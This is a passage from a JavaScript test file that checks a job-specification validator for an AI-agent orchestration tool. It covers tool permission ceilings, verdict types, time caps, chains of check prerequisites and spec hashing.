  const fromValidate = (await import('../src/validate.js')).hasNestedQuantifier;
  assert.equal(fromPlan, fromValidate, 'a second copy lets one side drift and the other stay blind');
});

// A second real plan-shape spec (job #4, TESTGEN): the base fixture above is a
// one-check job, this one carries two checks and the full tool ceiling.
const JOB4 = {
  schema: 'job-v1',
  job: 'aurora-testgen',
  description: 'write a pytest suite for the untested orchestrator; mutation kill-rate is the close; the agent authors the step plan',
  provider: 'anthropic-api',
  cadence: { unit: 'week', every: 1 },
  budgetUsd: 1.8,
  writeScope: ['tests/**'],
  goal: 'Write a pytest suite for src/aurora/agent/orchestrator.py that kills at least 45% of the frozen mutant set.',
  verdictType: 'green',
  // PRD item 27/M2: each stage's cmd is `python <token> …`, so each is a
  // script-shaped cmd under closeScriptCandidateToken and demands sha256 —
  // a dummy value, since this fixture never runs for real (pure validator
  // shape test).
  close: [
    { name: 'clean-run', cmd: 'python -m pytest -ra tests/test_orchestrator.py', expect: 0, gapKeep: '^FAILED', sha256: 'a'.repeat(64) },
    { name: 'form-floor', cmd: 'python check_form.py', expect: 0, judged: { pattern: 'collected (\\d+) items', min: 5 }, sha256: 'a'.repeat(64) },
    { name: 'verdict', cmd: 'python grade.py', expect: 0, sha256: 'a'.repeat(64) },
  ],
  tools: ['read', 'grep', 'write', 'edit', 'recall', 'get'],
  escalation: { mode: 'decision-ready' },
};
const mut4 = (fn) => { const j = clone(JOB4); fn(j); return j; };

test('the four-field plan shape validates green and returns the spec', () => {
  const r = validateJob(JOB4);
  assert.deepEqual(r.reds, []);
  assert.equal(r.ok, true);
  assert.deepEqual(r.job, JOB4);
});

test('tools is optional in the plan shape (the ceiling defaults to the full menu)', () => {
  const r = validateJob(mut4((j) => { delete j.tools; }));
  assert.deepEqual(r.reds, []);
});

test('VERDICT_TYPES ships frozen, and every type it names is admitted', () => {
  assert.deepEqual([...VERDICT_TYPES], ['green', 'soft-green', 'hitl']);
  assert.ok(Object.isFrozen(VERDICT_TYPES));
  // N4 slice 1 admitted hitl and softgreen module 3 admitted soft-green; the whole
  // admission table is pinned in tests/hitl.test.js and tests/softgreen-class.test.js
  assert.deepEqual([...LOCKED_VERDICTS], []);
  assert.ok(Object.isFrozen(LOCKED_VERDICTS));
});

test('a locked verdictType is a request-red with the type as a STRUCTURED verb field (admission demand, the ledger keys on it)', () => {
  // no type is locked today (softgreen module 3) — said out loud, because the loop
  // below iterates nothing and a silent no-op reads exactly like a passing check
  assert.deepEqual([...LOCKED_VERDICTS], []);
  for (const vt of LOCKED_VERDICTS) {
    const close = { type: 'rubric', criteria: 'summary reads well' };
    const r = validateJob(mut4((j) => { j.verdictType = vt; j.close = close; }));
    assert.equal(r.ok, false, `${vt} must red`);
    assert.equal(r.reds.length, 1, `exactly one red, got ${JSON.stringify(r.reds)}`);
    const red = r.reds[0];
    assert.equal(`${red.code}:${red.path}`, 'request-red:verdictType');
    assert.equal(red.verb, vt, 'the declared type rides the red as a structured field');
    assert.match(red.detail ?? '', /not at this rung/);
  }
});

test('request-red carries the LIB stamped at the emit site: a locked verdict is bareloop territory, a locked tool is bare-agent\'s', () => {
  // one code, two catalogues. The ledger keys attribution on this field, so
  // getting it wrong files a bareloop-catalogue refusal as an upstream bug
  // against bare-agent (the BA-2 misattribution class).
  for (const vt of LOCKED_VERDICTS) {
    const close = { type: 'rubric', criteria: 'summary reads well' };
    const r = validateJob(mut4((j) => { j.verdictType = vt; j.close = close; }));
    const red = r.reds.find((x) => x.code === 'request-red' && x.path === 'verdictType');
    assert.equal(red.lib, 'bareloop', `${vt} is OUR catalogue refusing, never an upstream gap`);
  }
  const t = validateJob(mut4((j) => { j.tools = ['read', ...LOCKED_TOOLS]; }));
  const toolRed = t.reds.find((x) => x.code === 'request-red' && x.path === 'tools');
  assert.equal(toolRed.verb, LOCKED_TOOLS[0]);
  assert.equal(toolRed.lib, 'bare-agent', 'a locked TOOL verb is demand against the worker-surface package');
});

test('plan-shape spec edits change the hash (a check edit is a new spec version)', () => {
  assert.notEqual(jobSpecHash(JOB4), jobSpecHash(mut4((j) => { j.close[0].cmd = 'python -m pytest -q'; })));
});




test('maxWallMs is OPTIONAL and has no default: a spec without it validates green and the field stays absent (never a silent fallback)', () => {
  const j = clone(JOB1);
  delete j.maxWallMs;
  const r = validateJob(j);
  assert.deepEqual(r.reds, []);
  assert.equal(r.job.maxWallMs, undefined, 'validateJob must NOT mint a default — F45: a defaulted cap is a silent second ceiling');
  assert.ok(!Object.prototype.hasOwnProperty.call(r.job, 'maxWallMs'), 'the absence is absence, not a zero or null');
});

test('maxWallMs accepts a positive integer of milliseconds', () => {
  const r = validateJob({ ...clone(JOB1), maxWallMs: 45 * 60_000 });
  assert.deepEqual(r.reds, []);
  assert.equal(r.job.maxWallMs, 2_700_000);
});

test('maxWallMs below one close timeout is a bounds red: addendum 1 measured enforcement as maxWallMs + closeTimeoutMs, so a budget under that cannot fund its own close', () => {
  const r = validateJob({ ...clone(JOB1), maxWallMs: 5_000 });
  assert.equal(r.ok, false);
  const red = r.reds.find((x) => x.path === 'maxWallMs');
  assert.equal(red.code, 'bounds');
  assert.match(red.detail, /close/i, 'the red must say WHY, not just "out of range"');
});

// ---- P: the widened catalog at the spec ceiling (design record 2026-07-28) ----

test('P: the full catalog is grantable at the spec ceiling', () => {
  const r = validateJob(mut4((j) => { j.tools = ['read', 'grep', 'write', 'edit', 'recall', 'get', 'impact', 'related', 'recent', 'compress', 'peek', 'stash', 'remember', 'forget']; }));
  assert.deepEqual(r.reds, []);
  assert.equal(r.ok, true);
});

test('P: a store-only ceiling is still scout-blind — isolate verbs are not read-capable', () => {
  // stash/remember/forget write the store; a ceiling of only those plus write-class
  // leaves the scout with an empty read menu, the exact degradation the rule catches
  const r = validateJob(mut4((j) => { j.tools = ['write', 'stash', 'remember']; }));
  assert.ok(r.reds.some((x) => /include at least one that can read/.test(x.detail ?? '')), JSON.stringify(r.reds));
});

test('P: run stays locked-but-listed — the widening never touched the lock', () => {
  const r = validateJob(mut4((j) => { j.tools = ['read', 'impact', 'run']; }));
  assert.ok(r.reds.some((x) => x.code === 'request-red' && x.verb === 'run'));
});

// ---- checkMenu: the derived chain (PRD v1.28) ----
// A picked ruler runs its prerequisites first. The expansion must be
// TRANSITIVE: a one-level expansion runs an INCOMPLETE chain, so a stage whose
// prerequisite has its own prerequisite false-reds for a reason that has
// nothing to do with the worker's edit — the exact failure `needs` exists to
// remove, one level deeper. Zero reachability today (no signed spec nests),
// so these pin the shape before a spec can reach it.

test('checkMenu expands needs TRANSITIVELY: a two-deep chain runs all of it, in close order', () => {
  const close = [
    { name: 'seed', cmd: 'git rev-parse SEED', expect: 0, offer: false },
    { name: 'build', cmd: 'npm run build', expect: 0 },
    { name: 'declarations', cmd: 'npm run build:types', expect: 0, needs: ['build'] },
    { name: 'api-superset', cmd: 'node check-api.mjs', expect: 0, needs: ['declarations'] },
  ];
  const menu = checkMenu(close);
  assert.deepEqual(menu.find((m) => m.name === 'api-superset').run.map((s) => s.name),
    ['build', 'declarations', 'api-superset'],
    'needs-of-needs runs too — an incomplete chain reds on missing declarations, not on the work');
  assert.deepEqual(menu.find((m) => m.name === 'declarations').run.map((s) => s.name), ['build', 'declarations']);
  assert.deepEqual(menu.find((m) => m.name === 'build').run.map((s) => s.name), ['build']);
});

test('checkMenu dedupes a diamond and keeps close-stage order, never the mention order', () => {
  const close = [
    { name: 'build', cmd: 'npm run build', expect: 0 },
    { name: 'left', cmd: 'node left.mjs', expect: 0, needs: ['build'] },
    { name: 'right', cmd: 'node right.mjs', expect: 0, needs: ['build'] },
    // names its prerequisites out of close order: the chain is the CLOSE's
    // order (which the validator already forces to be topological), not the
    // operator's typing order
    { name: 'both', cmd: 'node both.mjs', expect: 0, needs: ['right', 'left'] },
  ];
  const run = checkMenu(close).find((m) => m.name === 'both').run.map((s) => s.name);
  assert.deepEqual(run, ['build', 'left', 'right', 'both'], 'build runs ONCE, and the chain follows the close');
});

test('checkMenu refuses to loop on a needs CYCLE — terminates, each stage at most once', () => {
  // Unreachable through validateJob (needs must name EARLIER stages, so a cycle
  // is inexpressible in a signed close) — but checkMenu is exported and pure,
  // and a fixed-point walk that trusts its input is one hostile close away from
  // hanging the runner before any token burns.
  const close = [
    { name: 'a', cmd: 'node a.mjs', expect: 0, needs: ['b'] },
    { name: 'b', cmd: 'node b.mjs', expect: 0, needs: ['a'] },
  ];
  const menu = checkMenu(close);
  for (const m of menu) {
    const names = m.run.map((s) => s.name);
    assert.equal(new Set(names).size, names.length, `${m.name}: a stage appears at most once`);
    assert.equal(names[names.length - 1], m.name, 'the picked stage still runs last');
  }
  assert.deepEqual(menu.map((m) => m.run.map((s) => s.name)), [['b', 'a'], ['a', 'b']], 'deterministic, both directions');
});

// ── P7: jobLines / inputs ride the signed spec (docs/product/PANEL-BUILD.md "What goes into the signed spec") ──────

test('P7: jobLines and inputs validate, move the hash, and a spec without them keeps its hash', () => {
  const withBlock = mut((j) => {
    j.jobLines = [{ n: 1, text: 'Fix the suite', rule: "don't edit tests" }, { n: 2, text: 'Keep the API', rule: '' }];
    j.inputs = [{ n: 1, label: 'repo', value: '/home/me/r' }, { n: 2, label: 'spec', value: 'docs/spec.md' }];
  });
  const r = validateJob(withBlock);
  assert.deepEqual(r.reds, []);
  assert.notEqual(jobSpecHash(withBlock), jobSpecHash(JOB1));
  assert.equal(jobSpecHash(JOB1), jobSpecHash(clone(JOB1)));
});

test('P7: malformed jobLines / inputs red by path', () => {
  const codes = (j) => validateJob(j).reds.map((x) => `${x.code}@${x.path}`);
  assert.ok(codes(mut((j) => { j.jobLines = []; })).includes('invalid-value@jobLines'));
  assert.ok(codes(mut((j) => { j.jobLines = [{ n: 2, text: 'x', rule: '' }]; })).includes('invalid-value@jobLines[0].n'));
  assert.ok(codes(mut((j) => { j.jobLines = [{ n: 1, text: 'x', rule: '', extra: 1 }]; })).includes('unknown-field@jobLines[0].extra'));
  assert.ok(codes(mut((j) => { j.inputs = [{ n: 1, label: '', value: 'v' }]; })).includes('invalid-value@inputs[0].label'));
  assert.ok(codes(mut((j) => { j.inputs = [{ n: 1, label: 'repo' }]; })).includes('invalid-value@inputs[0].value'));
});

test('P7: jobLines[].rules sits BESIDE rule — admitted when it joins back to rule, red otherwise, and an old-shape spec keeps its exact hash', () => {
  const codes = (j) => validateJob(j).reds.map((x) => `${x.code}@${x.path}`);
  const withRules = mut((j) => { j.jobLines = [{ n: 1, text: 'Document it', rule: 'PASS: /** Adds a and b; returns sum */; FAIL: none', rules: ['PASS: /** Adds a and b; returns sum */', 'FAIL: none'] }]; });
  assert.deepEqual(validateJob(withRules).reds, []);
  assert.ok(codes(mut((j) => { j.jobLines = [{ n: 1, text: 'x', rule: 'a; b', rules: ['a'] }]; })).includes('invalid-value@jobLines[0].rules'));
  assert.ok(codes(mut((j) => { j.jobLines = [{ n: 1, text: 'x', rule: 'a', rules: 'a' }]; })).includes('invalid-value@jobLines[0].rules'));
  // an older spec (no `rules`) validates and hashes exactly as it did before the field existed
  const old = mut((j) => { j.jobLines = [{ n: 1, text: 'Fix the suite', rule: "don't edit tests" }, { n: 2, text: 'Keep the API', rule: '' }]; });
  assert.deepEqual(validateJob(old).reds, []);
  assert.equal(jobSpecHash(old), 'b76843e72acffd0f4db209fb24a148040f7bffdaf3ea8a0b192f14ddca6aa3ef');
});
